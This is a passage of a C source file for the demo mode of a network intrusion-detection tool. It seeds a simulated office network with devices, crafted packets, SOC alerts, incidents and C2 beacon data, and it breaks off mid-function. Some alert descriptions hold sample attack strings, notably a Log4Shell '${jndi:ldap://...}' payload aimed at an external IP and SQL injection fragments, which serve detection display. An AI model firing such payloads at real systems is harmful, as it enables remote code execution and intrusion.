/*
 * demo.c — Ashwire Demo / Vitrin Modu (--demo)
 *
 * Gercek aga, raw soketlere, iptables/tc veya ~/.config/ashwire dosyalarina
 * DOKUNMADAN tum motorlari gercekci bir kurumsal lab senaryosuyla doldurur
 * ve canli paket/3D nabiz akisi uretir.
 */
#include "demo.h"
#include "arp_scanner.h"
#include "arp_block.h"
#include "siphon.h"
#include "warden.h"
#include "zones.h"
#include "behavior.h"
#include "arbiter.h"
#include "arbiter_ratelimit.h"
#include "sonar.h"
#include "atlas.h"
#include "aegis.h"
#include "dossier.h"
#include "cve_db.h"
#include "storage.h"
#include "telemetry_log.h"

#include <arpa/inet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

static int g_demo_active = 0;
static double g_demo_last_tick = 0.0;
static uint32_t g_demo_seq = 0;

int demo_is_active(void) {
    return g_demo_active;
}

void demo_set_active(int active) {
    g_demo_active = active ? 1 : 0;
}

/* ==================================================================
 *   Ham Ethernet/IPv4/L4/L7 kare kurucular (SIPHON + ATLAS icin)
 * ================================================================== */

static void put_be16(unsigned char *p, uint16_t v) {
    p[0] = (unsigned char)((v >> 8) & 0xFF);
    p[1] = (unsigned char)(v & 0xFF);
}

static void put_be32(unsigned char *p, uint32_t v) {
    p[0] = (unsigned char)((v >> 24) & 0xFF);
    p[1] = (unsigned char)((v >> 16) & 0xFF);
    p[2] = (unsigned char)((v >> 8) & 0xFF);
    p[3] = (unsigned char)(v & 0xFF);
}

static void parse_mac6(const char *s, unsigned char out[6]) {
    unsigned int b[6] = {0};
    if (s && sscanf(s, "%x:%x:%x:%x:%x:%x",
                    &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) == 6) {
        for (int i = 0; i < 6; i++) out[i] = (unsigned char)(b[i] & 0xFF);
    } else {
        memset(out, 0, 6);
    }
}

static uint16_t ip_cksum(const unsigned char *buf, int len) {
    uint32_t sum = 0;
    for (int i = 0; i + 1 < len; i += 2)
        sum += ((uint32_t)buf[i] << 8) | buf[i + 1];
    if (len & 1) sum += ((uint32_t)buf[len - 1] << 8);
    while (sum >> 16) sum = (sum & 0xFFFFu) + (sum >> 16);
    return (uint16_t)(~sum & 0xFFFFu);
}

static int build_eth_ipv4(unsigned char *buf, int cap,
                          const char *smac, const char *dmac,
                          const char *sip, const char *dip,
                          uint8_t proto, uint8_t ttl, int payload_len) {
    if (cap < 34 + payload_len) return -1;
    parse_mac6(dmac, buf);
    parse_mac6(smac, buf + 6);
    buf[12] = 0x08;
    buf[13] = 0x00;

    unsigned char *ip = buf + 14;
    memset(ip, 0, 20);
    ip[0] = 0x45;
    put_be16(ip + 2, (uint16_t)(20 + payload_len));
    put_be16(ip + 4, (uint16_t)(0x4200 + (g_demo_seq & 0x3FFF)));
    ip[6] = 0x40; /* DF */
    ip[8] = ttl;
    ip[9] = proto;
    struct in_addr sa, da;
    inet_pton(AF_INET, sip, &sa);
    inet_pton(AF_INET, dip, &da);
    memcpy(ip + 12, &sa, 4);
    memcpy(ip + 16, &da, 4);
    put_be16(ip + 10, ip_cksum(ip, 20));
    return 34;
}

static void inject_tcp_frame(const char *smac, const char *dmac,
                             const char *sip, const char *dip,
                             uint16_t sport, uint16_t dport,
                             uint8_t flags, const unsigned char *payload,
                             int plen, double ts) {
    unsigned char buf[512];
    if (plen < 0) plen = 0;
    if (54 + plen > (int)sizeof(buf)) plen = (int)sizeof(buf) - 54;
    int off = build_eth_ipv4(buf, (int)sizeof(buf), smac, dmac, sip, dip,
                             6, 64, 20 + plen);
    if (off < 0) return;

    unsigned char *tcp = buf + off;
    memset(tcp, 0, 20);
    put_be16(tcp + 0, sport);
    put_be16(tcp + 2, dport);
    put_be32(tcp + 4, 0x1A2B3C00u + g_demo_seq * 137u);
    put_be32(tcp + 8, (flags & 0x10) ? (0x9C8D7E00u + g_demo_seq * 89u) : 0u);
    tcp[12] = 0x50; /* 20 byte header */
    tcp[13] = flags;
    put_be16(tcp + 14, 64240);
    if (plen > 0 && payload) memcpy(tcp + 20, payload, (size_t)plen);

    g_demo_seq++;
    full_monitor_demo_inject_frame(buf, off + 20 + plen, ts);
}

static void inject_tls_sni_frame(const char *smac, const char *dmac,
                                 const char *sip, const char *dip,
                                 uint16_t sport, uint16_t dport,
                                 const char *sni, double ts) {
    unsigned char tls[256];
    int slen = (int)strlen(sni);
    if (slen <= 0 || slen > 100) return;

    /* SNI extension: type(2) + ext_len(2) + list_len(2) + name_type(1) + name_len(2) + name */
    int sni_ext_len = 2 + 1 + 2 + slen;
    int exts_len = 4 + sni_ext_len;
    /* ClientHello body: ver(2) + rand(32) + sid_len(1) + cs_len(2) + cs(4) + comp_len(1) + comp(1) + exts_len(2) + exts */
    int ch_body = 2 + 32 + 1 + 2 + 4 + 1 + 1 + 2 + exts_len;
    int rec_len = 4 + ch_body;
    int o = 0;

    tls[o++] = 0x16; /* Handshake */
    tls[o++] = 0x03; tls[o++] = 0x01; /* TLS 1.0 record */
    put_be16(tls + o, (uint16_t)rec_len); o += 2;

    tls[o++] = 0x01; /* ClientHello */
    tls[o++] = 0x00;
    put_be16(tls + o, (uint16_t)ch_body); o += 2;

    tls[o++] = 0x03; tls[o++] = 0x03; /* TLS 1.2 */
    for (int i = 0; i < 32; i++) tls[o++] = (unsigned char)((g_demo_seq * 17 + i * 31) & 0xFF);
    tls[o++] = 0x00; /* session id len */
    put_be16(tls + o, 4); o += 2;
    tls[o++] = 0x13; tls[o++] = 0x01; /* TLS_AES_128_GCM_SHA256 */
    tls[o++] = 0x13; tls[o++] = 0x02; /* TLS_AES_256_GCM_SHA384 */
    tls[o++] = 0x01; tls[o++] = 0x00; /* compression null */

    put_be16(tls + o, (uint16_t)exts_len); o += 2;
    put_be16(tls + o, 0x0000); o += 2; /* server_name ext */
    put_be16(tls + o, (uint16_t)sni_ext_len); o += 2;
    put_be16(tls + o, (uint16_t)(1 + 2 + slen)); o += 2;
    tls[o++] = 0x00; /* host_name */
    put_be16(tls + o, (uint16_t)slen); o += 2;
    memcpy(tls + o, sni, (size_t)slen); o += slen;

    inject_tcp_frame(smac, dmac, sip, dip, sport, dport, 0x18 /* PSH+ACK */, tls, o, ts);
}

static void inject_http_frame(const char *smac, const char *dmac,
                              const char *sip, const char *dip,
                              uint16_t sport, uint16_t dport,
                              const char *host, const char *path, double ts) {
    char req[256];
    int n = snprintf(req, sizeof(req),
                     "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n",
                     path, host);
    if (n > 0)
        inject_tcp_frame(smac, dmac, sip, dip, sport, dport, 0x18,
                         (const unsigned char *)req, n, ts);
}

static void inject_dns_frame(const char *smac, const char *dmac,
                             const char *sip, const char *dip,
                             uint16_t sport, uint16_t dport,
                             const char *qname, int is_response,
                             const char *ans_ip, double ts) {
    unsigned char dns[256];
    memset(dns, 0, sizeof(dns));
    int o = 0;
    put_be16(dns + o, (uint16_t)(0xA100 + (g_demo_seq & 0x0FFF))); o += 2;
    put_be16(dns + o, is_response ? 0x8180 : 0x0100); o += 2;
    put_be16(dns + o, 1); o += 2; /* QDCOUNT */
    put_be16(dns + o, (is_response && ans_ip) ? 1 : 0); o += 2; /* ANCOUNT */
    o += 4; /* NSCOUNT, ARCOUNT */

    const char *p = qname;
    while (*p) {
        const char *dot = strchr(p, '.');
        int len = dot ? (int)(dot - p) : (int)strlen(p);
        if (len <= 0 || len > 63 || o + 1 + len + 6 >= (int)sizeof(dns)) break;
        dns[o++] = (unsigned char)len;
        memcpy(dns + o, p, (size_t)len);
        o += len;
        if (!dot) break;
        p = dot + 1;
    }
    dns[o++] = 0x00;
    put_be16(dns + o, 1); o += 2; /* QTYPE A */
    put_be16(dns + o, 1); o += 2; /* QCLASS IN */

    if (is_response && ans_ip && o + 16 < (int)sizeof(dns)) {
        dns[o++] = 0xC0; dns[o++] = 0x0C; /* ptr to qname */
        put_be16(dns + o, 1); o += 2; /* TYPE A */
        put_be16(dns + o, 1); o += 2; /* CLASS IN */
        put_be32(dns + o, 300); o += 4; /* TTL */
        put_be16(dns + o, 4); o += 2; /* RDLENGTH */
        struct in_addr a;
        inet_pton(AF_INET, ans_ip, &a);
        memcpy(dns + o, &a, 4); o += 4;
    }

    unsigned char buf[512];
    int off = build_eth_ipv4(buf, (int)sizeof(buf), smac, dmac, sip, dip,
                             17, 64, 8 + o);
    if (off < 0) return;
    unsigned char *udp = buf + off;
    put_be16(udp + 0, sport);
    put_be16(udp + 2, dport);
    put_be16(udp + 4, (uint16_t)(8 + o));
    put_be16(udp + 6, 0);
    memcpy(udp + 8, dns, (size_t)o);
    g_demo_seq++;
    full_monitor_demo_inject_frame(buf, off + 8 + o, ts);
}

static void inject_icmp_frame(const char *smac, const char *dmac,
                              const char *sip, const char *dip,
                              uint8_t type, double ts) {
    unsigned char buf[128];
    int plen = 32;
    int off = build_eth_ipv4(buf, (int)sizeof(buf), smac, dmac, sip, dip,
                             1, 64, 8 + plen);
    if (off < 0) return;
    unsigned char *ic = buf + off;
    memset(ic, 0, (size_t)(8 + plen));
    ic[0] = type; /* 8=request, 0=reply */
    put_be16(ic + 4, 0x4201);
    put_be16(ic + 6, (uint16_t)(g_demo_seq & 0xFFFF));
    for (int i = 0; i < plen; i++) ic[8 + i] = (unsigned char)('a' + (i % 26));
    put_be16(ic + 2, ip_cksum(ic, 8 + plen));
    g_demo_seq++;
    full_monitor_demo_inject_frame(buf, off + 8 + plen, ts);
}

static void inject_arp_frame(const char *smac, const char *dmac,
                             const char *sip, const char *dip,
                             uint16_t opcode, double ts) {
    unsigned char buf[60];
    memset(buf, 0, sizeof(buf));
    parse_mac6(dmac, buf);
    parse_mac6(smac, buf + 6);
    buf[12] = 0x08; buf[13] = 0x06;
    put_be16(buf + 14, 1); /* Ethernet */
    put_be16(buf + 16, 0x0800); /* IPv4 */
    buf[18] = 6; buf[19] = 4;
    put_be16(buf + 20, opcode);
    parse_mac6(smac, buf + 22);
    struct in_addr sa, da;
    inet_pton(AF_INET, sip, &sa);
    inet_pton(AF_INET, dip, &da);
    memcpy(buf + 28, &sa, 4);
    if (opcode == 2) parse_mac6(dmac, buf + 32);
    memcpy(buf + 38, &da, 4);
    g_demo_seq++;
    full_monitor_demo_inject_frame(buf, 42, ts);
}

/* ==================================================================
 *   1. Cihaz Envanteri (arp_scanner)
 * ================================================================== */

typedef struct {
    const char *ip;
    const char *mac;
    const char *vendor;
    const char *hostname;
    const char *type;
    RiskLevel   risk;
    int         is_gateway;
    int         is_local;
} DemoDevSpec;

static const DemoDevSpec k_demo_devs[] = {
    { "10.42.0.1",   "D4:CA:6D:10:42:01", "MikroTik RouterOS",   "gw-core-01",      "Router/Gateway", RISK_NONE,     1, 0 },
    { "10.42.0.5",   "54:E1:AD:10:42:05", "Lenovo ThinkPad",     "ashwire-soc",     "Bilgisayar",     RISK_NONE,     0, 1 },
    { "10.42.0.10",  "00:1B:21:10:42:10", "Dell PowerEdge",      "prod-web-01",     "Bilgisayar",     RISK_HIGH,     0, 0 },
    { "10.42.0.15",  "00:11:32:10:42:15", "Synology Inc.",       "nas-vault-01",    "Bilgisayar",     RISK_HIGH,     0, 0 },
    { "10.42.0.22",  "C0:56:E3:10:42:22", "Hikvision Digital",   "cam-lobby-02",    "IoT / Camera",   RISK_MEDIUM,   0, 0 },
    { "10.42.0.35",  "0C:C4:7A:10:42:35", "Supermicro",          "ci-runner-01",    "Bilgisayar",     RISK_MEDIUM,   0, 0 },
    { "10.42.0.41",  "A4:83:E7:10:42:41", "Apple Inc.",          "dev-macbook-pro", "Bilgisayar",     RISK_LOW,      0, 0 },
    { "10.42.0.48",  "3C:D9:2B:10:42:48", "HP Enterprise",       "win11-finance",   "Bilgisayar",     RISK_MEDIUM,   0, 0 },
    { "10.42.0.64",  "F0:18:98:10:42:64", "Apple Inc.",          "iphone-elvan",    "Mobil",          RISK_NONE,     0, 0 },
    { "10.42.0.72",  "8C:79:F5:10:42:72", "Samsung Electronics", "smart-tv-lounge", "IoT",            RISK_LOW,      0, 0 },
    { "10.42.0.88",  "64:CC:2E:10:42:88", "Xiaomi Comm.",        "guest-android",   "Mobil",          RISK_LOW,      0, 0 },
    { "10.42.0.199", "02:DE:AD:99:19:90", "VMware / Spoofed",    "rogue-kali-99",   "Bilinmeyen",     RISK_CRITICAL, 0, 0 },
};
#define DEMO_DEV_COUNT ((int)(sizeof(k_demo_devs) / sizeof(k_demo_devs[0])))

/* One range covers the whole demo office, so the devices are assigned by hand. */
static void demo_seed_zones(void) {
    static const struct { const char *name; int level; const char *ips[7]; } k_zones[] = {
        { "Server room", 2, { "10.42.0.1", "10.42.0.5", "10.42.0.10", "10.42.0.15", "10.42.0.35" } },
        { "Office",      1, { "10.42.0.41", "10.42.0.48" } },
        { "Lobby",       0, { "10.42.0.22", "10.42.0.64", "10.42.0.72", "10.42.0.88", "10.42.0.199" } },
    };
    zones_reload();
    for (size_t i = 0; i < sizeof(k_zones) / sizeof(k_zones[0]); i++) {
        Zone z = { .level = k_zones[i].level };
        char err[96];
        snprintf(z.name, sizeof(z.name), "%s", k_zones[i].name);
        int id = zones_save(&z, err, sizeof(err));
        for (int k = 0; k < 7 && k_zones[i].ips[k]; k++)
            for (int d = 0; d < DEMO_DEV_COUNT; d++)
                if (strcmp(k_demo_devs[d].ip, k_zones[i].ips[k]) == 0) zones_assign(k_demo_devs[d].mac, id);
    }
}

static void demo_seed_scanner(void) {
    static ScanResults sr;   /* MAX_DEVICES=4096: 2.2MB stack yerine BSS */
    memset(&sr, 0, sizeof(sr));
    time_t now = time(NULL);

    strncpy(sr.gateway_ip,    "10.42.0.1",         sizeof(sr.gateway_ip) - 1);
    strncpy(sr.gateway_mac,   "D4:CA:6D:10:42:01", sizeof(sr.gateway_mac) - 1);
    strncpy(sr.local_ip,      "10.42.0.5",         sizeof(sr.local_ip) - 1);
    strncpy(sr.local_mac,     "54:E1:AD:10:42:05", sizeof(sr.local_mac) - 1);
    strncpy(sr.local_iface,   "eth0",              sizeof(sr.local_iface) - 1);
    strncpy(sr.network_range, "10.42.0.0/24",      sizeof(sr.network_range) - 1);
    sr.scan_count = 4;
    sr.last_scan_time = now - 6;

    for (int i = 0; i < DEMO_DEV_COUNT; i++) {
        Device *d = &sr.devices[sr.device_count++];
        memset(d, 0, sizeof(*d));
        strncpy(d->ip,       k_demo_devs[i].ip,       sizeof(d->ip) - 1);
        strncpy(d->mac,      k_demo_devs[i].mac,      sizeof(d->mac) - 1);
        strncpy(d->vendor,   k_demo_devs[i].vendor,   sizeof(d->vendor) - 1);
        strncpy(d->hostname, k_demo_devs[i].hostname, sizeof(d->hostname) - 1);
        strncpy(d->type,     k_demo_devs[i].type,     sizeof(d->type) - 1);
        d->risk = k_demo_devs[i].risk;
        d->is_gateway = k_demo_devs[i].is_gateway;
        d->is_local   = k_demo_devs[i].is_local;
        d->discovered_at = now - (i == DEMO_DEV_COUNT - 1 ? 420 : 3600 - i * 110);
        d->last_seen = now - (i % 4);

        if (d->is_gateway) sr.routers++;
        else if (strstr(d->type, "Bilgisayar")) sr.computers++;
        else if (strstr(d->type, "Mobil")) sr.mobile++;
        else if (strstr(d->type, "IoT")) sr.iot++;
        else sr.unknown++;

        if (d->risk == RISK_HIGH || d->risk == RISK_CRITICAL) sr.high_risk++;
        else if (d->risk == RISK_MEDIUM) sr.medium_risk++;
    }
    sr.total = sr.device_count;
    scanner_demo_set_results(&sr);

    scanner_log("Interface: eth0 | IP: 10.42.0.5 | Subnet: 10.42.0.0/24");
    scanner_log("Gateway: 10.42.0.1 (D4:CA:6D:10:42:01)");
    scanner_log("ARP discovery complete: %d active hosts classified", DEMO_DEV_COUNT);
    scanner_log("WARNING: Unknown MAC detected -> 10.42.0.199 (02:DE:AD:99:19:90)");
    scanner_log("WARDEN IDS + ARBITER + AEGIS SOAR synchronized");
}

/* ==================================================================
 *   2. WARDEN IDS (Alarmlar, Tehdit Haritasi, Korelasyonlu Olaylar)
 * ================================================================== */

static void demo_push_alert(const char *sig, const char *src, const char *dst,
                            uint16_t sport, uint16_t dport, int secs_ago,
                            double score, const char *sev, const char *desc,
                            int status, const char *note,
                            uint8_t conf, uint8_t ev_bits, const char *fp_reason) {
    IdsGuiAlert a;
    memset(&a, 0, sizeof(a));
    strncpy(a.sig_name, sig, sizeof(a.sig_name) - 1);
    strncpy(a.src_ip, src, sizeof(a.src_ip) - 1);
    strncpy(a.dst_ip, dst, sizeof(a.dst_ip) - 1);
    a.src_port = sport;
    a.dst_port = dport;
    time_t t = time(NULL) - secs_ago;
    struct tm tmv;
    localtime_r(&t, &tmv);
    strftime(a.timestamp, sizeof(a.timestamp), "%H:%M:%S", &tmv);
    a.score = score;
    strncpy(a.severity, sev, sizeof(a.severity) - 1);
    strncpy(a.description, desc, sizeof(a.description) - 1);
    a.status = status;
    if (note) strncpy(a.note, note, sizeof(a.note) - 1);
    a.confidence = conf;
    a.evidence_bits = ev_bits;
    if (fp_reason) strncpy(a.fp_reason, fp_reason, sizeof(a.fp_reason) - 1);
    ids_demo_seed_alert(&a);
}

static void demo_seed_warden(void) {
    time_t now = time(NULL);
    ids_set_network_range("10.42.0.0/24");
    ids_set_mac_context("54:E1:AD:10:42:05", "D4:CA:6D:10:42:01",
                        "10.42.0.1", "10.42.0.5");

    /* 14 realistic SOC alerts (pushed oldest -> newest so latest CRITICAL is on top) */
    demo_push_alert("mDNS / NetBIOS Discovery Noise", "10.42.0.72", "10.42.0.255",
                    5353, 5353, 470, 0.24, "LOW",
                    "High-frequency mDNS service announcements from Smart TV",
                    IDS_ALERT_STATUS_FALSEPOS,
                    "Normal local discovery traffic",
                    35, IDS_EV_REPEATED, "Local mDNS broadcast");

    demo_push_alert("ICMP Network Sweep (Ping Sweep)", "10.42.0.41", "10.42.0.1",
                    0, 0, 410, 0.32, "LOW",
                    "ICMP Echo sweep across 18 targets in 10.42.0.0/24",
                    IDS_ALERT_STATUS_FALSEPOS,
                    "Scheduled developer network test (false positive)",
                    42, IDS_EV_THRESHOLD_MET, "Scheduled developer scan");

    demo_push_alert("TCP SYN Flood Anomaly", "10.42.0.199", "10.42.0.35",
                    38110, 8080, 355, 0.73, "HIGH",
                    "180+ half-open SYN packets/sec targeting port 8080",
                    IDS_ALERT_STATUS_ACK,
                    "Traffic normalized after quarantine",
                    86, IDS_EV_THRESHOLD_MET | IDS_EV_REPEATED, NULL);

    demo_push_alert("DNS Anomaly (IoT C2 Beacon)", "10.42.0.22", "185.220.101.42",
                    51990, 53, 305, 0.68, "MEDIUM",
                    "Periodic 30s external DNS queries (telemetry.c2-relay.net)",
                    IDS_ALERT_STATUS_REVIEWING,
                    "IoT camera VLAN isolation scheduled",
                    78, IDS_EV_REPEATED | IDS_EV_EXTERNAL_SRC, NULL);

    demo_push_alert("Slow (Stealth) Port Scan", "10.42.0.22", "10.42.0.15",
                    47220, 445, 260, 0.64, "MEDIUM",
                    "Low-and-slow scan across 26 distinct ports over 180s",
                    IDS_ALERT_STATUS_NEW, NULL,
                    74, IDS_EV_THRESHOLD_MET | IDS_EV_MULTI_PORT, NULL);

    demo_push_alert("Cleartext Credentials (HTTP Basic)", "10.42.0.48", "10.42.0.15",
                    59210, 80, 215, 0.76, "HIGH",
                    "Unencrypted HTTP Authorization: Basic header observed",
                    IDS_ALERT_STATUS_REVIEWING,
                    "Migrate finance workstation to HTTPS management portal",
                    96, IDS_EV_HANDSHAKE_SEEN | IDS_EV_PAYLOAD_MATCH, NULL);

    demo_push_alert("SMB Brute Force / Auth Spray", "10.42.0.199", "10.42.0.15",
                    52180, 445, 178, 0.82, "HIGH",
                    "Repeated SMB authentication attempts against nas-vault-01 (445/TCP)",
                    IDS_ALERT_STATUS_NEW, NULL,
                    85, IDS_EV_THRESHOLD_MET | IDS_EV_HANDSHAKE_SEEN, NULL);

    demo_push_alert("Rapid TCP SYN Port Scan", "10.42.0.199", "10.42.0.10",
                    41002, 443, 145, 0.81, "HIGH",
                    "SYN probes to 96 distinct ports within 10 seconds",
                    IDS_ALERT_STATUS_ACK,
                    "Reconnaissance stage — correlated with Incident #1",
                    92, IDS_EV_THRESHOLD_MET | IDS_EV_MULTI_PORT, NULL);

    demo_push_alert("SSH Brute Force Attack", "10.42.0.199", "10.42.0.10",
                    55204, 22, 118, 0.84, "HIGH",
                    "42 failed SSH login attempts within 10s window",
                    IDS_ALERT_STATUS_ACK,
                    "AEGIS rate limit (512/256 kbps) + fail2ban confirmed",
                    88, IDS_EV_THRESHOLD_MET | IDS_EV_REPEATED, NULL);

    demo_push_alert("Log4Shell JNDI Payload", "10.42.0.199", "10.42.0.35",
                    49310, 8080, 96, 0.94, "CRITICAL",
                    "Jenkins HTTP header matched ${jndi:ldap://185.220.101.42/a}",
                    IDS_ALERT_STATUS_REVIEWING,
                    "ci-runner-01 scheduled for Jenkins 2.440 patch window",
                    95, IDS_EV_HANDSHAKE_SEEN | IDS_EV_PAYLOAD_MATCH, NULL);

    demo_push_alert("SQL Injection Attempt (HTTP)", "10.42.0.199", "10.42.0.10",
                    48920, 80, 75, 0.89, "CRITICAL",
                    "HTTP payload matched UNION SELECT / OR 1=1 signature",
                    IDS_ALERT_STATUS_NEW, NULL,
                    89, IDS_EV_HANDSHAKE_SEEN | IDS_EV_PAYLOAD_MATCH, NULL);

    demo_push_alert("DNS Tunneling / DGA (C2)", "10.42.0.199", "185.220.101.42",
                    53814, 53, 52, 0.91, "CRITICAL",
                    "28 high-entropy unique subdomain queries (*.c2-relay.net)",
                    IDS_ALERT_STATUS_NEW, NULL,
                    91, IDS_EV_THRESHOLD_MET | IDS_EV_REPEATED | IDS_EV_EXTERNAL_SRC, NULL);

    demo_push_alert("Meterpreter / Reverse Shell Port", "10.42.0.199", "10.42.0.10",
                    51492, 4444, 34, 0.95, "CRITICAL",
                    "Active TCP session on known C2/Meterpreter port (4444)",
                    IDS_ALERT_STATUS_REVIEWING,
                    "Reviewing outbound sockets and Apache access logs on prod-web-01",
                    94, IDS_EV_HANDSHAKE_SEEN | IDS_EV_KNOWN_BAD_PORT | IDS_EV_PAYLOAD_MATCH, NULL);

    demo_push_alert("ARP Spoof / MITM Attack", "10.42.0.199", "10.42.0.1",
                    0, 0, 18, 0.97, "CRITICAL",
                    "Forged ARP Reply: MAC change for 10.42.0.1 (02:DE:AD:99:19:90)",
                    IDS_ALERT_STATUS_ACK,
                    "AEGIS quarantine applied (ARP CUT + forensic PCAP saved)",
                    98, IDS_EV_THRESHOLD_MET | IDS_EV_REPEATED, NULL);

    /* Host Tehdit Haritasi */
    ids_demo_seed_host("10.42.0.199", "rogue-kali-99", 96, 8,  14820, 4120, 142, 12, 9, 96,
                       IDS_F_SCAN | IDS_F_BRUTEFORCE | IDS_F_MALWARE | IDS_F_ARPSPOOF | IDS_F_TUNNEL | IDS_F_FLOOD);
    ids_demo_seed_host("10.42.0.22",  "cam-lobby-02",  48, 12, 4210,  1980, 34,  18, 4, 26,
                       IDS_F_SCAN | IDS_F_DNS);
    ids_demo_seed_host("10.42.0.48",  "win11-finance", 24, 15, 6890,  9420, 28,  22, 5, 8,
                       IDS_F_CRED);
    ids_demo_seed_host("10.42.0.10",  "prod-web-01",   6,  88, 18420, 24910, 19, 134, 4, 6, 0);
    ids_demo_seed_host("10.42.0.15",  "nas-vault-01",  4,  62, 11240, 15800, 14, 78,  3, 4, 0);
    ids_demo_seed_host("10.42.0.35",  "ci-runner-01",  8,  54, 9320,  12450, 22, 64,  5, 7, 0);
    ids_demo_seed_host("10.42.0.41",  "dev-macbook-pro", 12, 4, 15640, 19230, 42, 38, 11, 9, IDS_F_SWEEP);
    ids_demo_seed_host("10.42.0.72",  "smart-tv-lounge", 5, 2,  3410,  28400, 16, 14, 3, 3, 0);
    ids_demo_seed_host("10.42.0.64",  "iphone-elvan",    2, 0,  4920,  14320, 21, 19, 6, 4, 0);
    ids_demo_seed_host("10.42.0.1",   "gw-core-01",      0, 35, 64200, 58100, 88, 94, 12, 14, 0);
    ids_demo_seed_host("10.42.0.5",   "ashwire-soc",     0, 0,  8120,  9450,  18, 16, 11, 12, 0);

    /* Akislar (top_victim_ip / top_attacker_ip icin) */
    ids_demo_seed_flow("10.42.0.199", "10.42.0.10", 51492, 4444, 6,  3840, 1420000);
    ids_demo_seed_flow("10.42.0.199", "10.42.0.15", 52180, 445,  6,  1620, 480000);
    ids_demo_seed_flow("10.42.0.199", "10.42.0.35", 49310, 8080, 6,  1980, 620000);
    ids_demo_seed_flow("10.42.0.199", "10.42.0.1",  0,     0,    1,  940,  78000);
    ids_demo_seed_flow("10.42.0.22",  "10.42.0.15", 47220, 445,  6,  860,  194000);
    ids_demo_seed_flow("10.42.0.48",  "10.42.0.15", 59210, 80,   6,  1240, 540000);
    ids_demo_seed_flow("10.42.0.41",  "10.42.0.10", 53100, 443,  6,  2180, 2940000);
    ids_demo_seed_flow("10.42.0.72",  "10.42.0.1",  54112, 443,  17, 4820, 6420000);

    /* SOC v3 Correlated Incidents */
    ids_demo_seed_incident("10.42.0.199", "10.42.0.10", 4,
                           IDS_F_SCAN | IDS_F_BRUTEFORCE | IDS_F_MALWARE, 3,
                           "CRITICAL", 0.95, "Meterpreter / Reverse Shell Port",
                           now - 145, now - 34);
    ids_demo_seed_incident("10.42.0.199", "10.42.0.1", 2,
                           IDS_F_ARPSPOOF | IDS_F_TUNNEL, 3,
                           "CRITICAL", 0.97, "ARP Spoof / MITM Attack",
                           now - 68, now - 18);
    ids_demo_seed_incident("10.42.0.199", "10.42.0.35", 2,
                           IDS_F_MALWARE | IDS_F_FLOOD, 2,
                           "CRITICAL", 0.94, "Log4Shell JNDI Payload",
                           now - 355, now - 96);
    ids_demo_seed_incident("10.42.0.199", "10.42.0.15", 1,
                           IDS_F_BRUTEFORCE, 2,
                           "HIGH", 0.82, "SMB Brute Force / Auth Spray",
                           now - 178, now - 178);
    ids_demo_seed_incident("10.42.0.22", "10.42.0.15", 2,
                           IDS_F_SCAN | IDS_F_DNS, 1,
                           "MEDIUM", 0.68, "DNS Anomaly (IoT C2 Beacon)",
                           now - 305, now - 260);

    ids_demo_set_stats(48290, 14, 184, 312, 11, 37);

    /* Faz 2 Demo Seed: populate Behavioral host baselines & jittered C2 beacon radar */
    behavior_init();
    behavior_set_params(86400, 5, 10ULL * 1024ULL * 1024ULL);
    for (int i = 0; i < 6; i++) {
        behavior_observe_flow_at("10.42.0.48", "142.250.185.78", 443, 6, IDS_DIR_OUTBOUND,
                                 48000 + (uint64_t)i * 4096, "chrome.exe",
                                 "t13d1516h2_8daaf6152771_b0da82dd1658", now - 3600 * (6 - i));
        behavior_observe_flow_at("10.42.0.10", "10.42.0.15", 445, 6, IDS_DIR_LATERAL,
                                 16384, "nginx", NULL, now - 3600 * (6 - i));
    }
    {
        struct in_addr sa, da;
        inet_pton(AF_INET, "10.42.0.199", &sa);
        inet_pton(AF_INET, "185.220.101.42", &da);
        const double jd[10] = { 38.0, 74.0, 46.0, 72.0, 51.0, 68.0, 42.0, 76.0, 49.0, 65.0 };
        double bt = (double)(now - 900);
        for (int i = 0; i <= 10; i++) {
            if (i > 0) bt += jd[i - 1];
            behavior_observe_beacon_ex(ntohl(sa.s_addr), ntohl(da.s_addr), 443,
                                       bt, 148 + (uint32_t)(i % 3) * 2,
                                       "cdn-sync.malicious-c2.test", NULL, 0);
        }
        behavior_beacon_set_level("10.42.0.199", "185.220.101.42", 443, IDS_BEACON_C2);
    }
}

/* ==================================================================
 *   3. SONAR (Port Tarama + Gercek Offline CVE Eslestirme)
 * ================================================================== */

static void demo_add_port(PortResult *arr, int *cnt, int port, PortStatus st,
                          const char *svc, const char *prod, const char *ver,
                          const char *info, const char *banner,
                          double rtt, int ttl, int is_ssl, int conf,
                          const char *os_hint) {
    PortResult *p = &arr[(*cnt)++];
    memset(p, 0, sizeof(*p));
    p->port = port;
    p->status = st;
    if (svc)     strncpy(p->service, svc, sizeof(p->service) - 1);
    if (prod)    strncpy(p->product, prod, sizeof(p->product) - 1);
    if (ver)     strncpy(p->version, ver, sizeof(p->version) - 1);
    if (info)    strncpy(p->info, info, sizeof(p->info) - 1);
    if (banner)  strncpy(p->banner, banner, sizeof(p->banner) - 1);
    p->rtt_ms = rtt;
    p->ttl = ttl;
    p->is_ssl = is_ssl;
    p->version_confidence = conf;
    if (os_hint) strncpy(p->os_hint, os_hint, sizeof(p->os_hint) - 1);
    p->actual_method = PS_METHOD_RAW_IP;
}

static void demo_finish_target(const char *ip, const char *os, int os_conf,
                               double scan_sec, double pps,
                               PortResult *ports, int nports, int closed_n) {
    PortScanResults r;
    memset(&r, 0, sizeof(r));
    strncpy(r.target_ip, ip, sizeof(r.target_ip) - 1);
    r.ports = ports;
    r.ports_count = nports;
    r.ports_capacity = nports;
    for (int i = 0; i < nports; i++) {
        if (ports[i].status == PORT_OPEN) r.open_count++;
        else if (ports[i].status == PORT_FILTERED) r.filtered_count++;
        if (ports[i].version[0]) r.version_detected++;
    }
    r.closed_count = closed_n;
    r.total_scanned = nports + closed_n;
    r.total_target_ports = nports + closed_n;
    r.packets_sent = (nports + closed_n) * 2;
    r.scan_time_sec = scan_sec;
    r.actual_pps = pps;
    r.is_scanning = 0;
    r.scan_complete = 1;
    strncpy(r.os_guess, os, sizeof(r.os_guess) - 1);
    r.os_confidence = os_conf;
    r.scan_type = PS_SCAN_SYN;
    StealthConfig def = STEALTH_CONFIG_DEFAULT;
    r.stealth = def;
    portscan_demo_add_target(&r);
}

static void demo_seed_sonar(void) {
    cve_db_init();

    /* Hedef 1: prod-web-01 (10.42.0.10) — zengin kritik CVE seti */
    {
        PortResult p[10];
        int n = 0;
